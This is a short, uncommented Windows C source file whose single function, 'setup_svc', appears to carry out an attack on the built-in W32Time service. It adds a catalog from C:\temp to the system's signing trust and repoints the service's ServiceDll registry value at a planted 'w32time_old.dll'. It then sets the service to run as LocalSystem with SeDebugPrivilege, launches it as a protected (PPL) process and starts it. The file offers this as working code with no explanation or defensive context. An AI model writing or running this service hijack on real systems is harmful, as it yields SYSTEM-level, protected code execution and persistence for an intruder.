#include <windows.h>
#include <wincrypt.h>
#include <winsvc.h>
#include <mscat.h>

int setup_svc(void) {
    HCATADMIN hCat = NULL;
    static const GUID drv_guid = { 0xf750e6c3, 0x38ee, 0x11d1, {0x85, 0xe5, 0x00, 0xc0, 0x4f, 0xc2, 0x95, 0xee} };
    CryptCATAdminAcquireContext(&hCat, &drv_guid, 0);
    CryptCATAdminAddCatalog(hCat, L"C:\\temp\\old.cat", NULL, 0);

    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    SC_HANDLE svc = OpenServiceW(scm, L"W32Time", SERVICE_CHANGE_CONFIG | SERVICE_START);
    ChangeServiceConfigW(svc, SERVICE_NO_CHANGE, SERVICE_NO_CHANGE, SERVICE_NO_CHANGE,
                         NULL, NULL, NULL, NULL, L"LocalSystem", L"", NULL);

    HKEY hk = NULL;
    RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\W32Time\\Parameters", 0, KEY_SET_VALUE, &hk);
    const char *dll = "C:\\temp\\w32time_old.dll";
    RegSetValueExA(hk, "ServiceDll", 0, REG_EXPAND_SZ, (const BYTE*)dll, 24);
    RegCloseKey(hk);

    SERVICE_REQUIRED_PRIVILEGES_INFOW priv;
    priv.pmszRequiredPrivileges = L"SeDebugPrivilege\0";
    ChangeServiceConfig2W(svc, SERVICE_CONFIG_REQUIRED_PRIVILEGES_INFO, &priv);

    SERVICE_LAUNCH_PROTECTED_INFO ppl;
    ppl.dwLaunchProtected = SERVICE_LAUNCH_PROTECTED_WINDOWS_LIGHT;
    ChangeServiceConfig2W(svc, SERVICE_CONFIG_LAUNCH_PROTECTED, &ppl);
    StartServiceW(svc, 0, NULL);
    return 0;
}
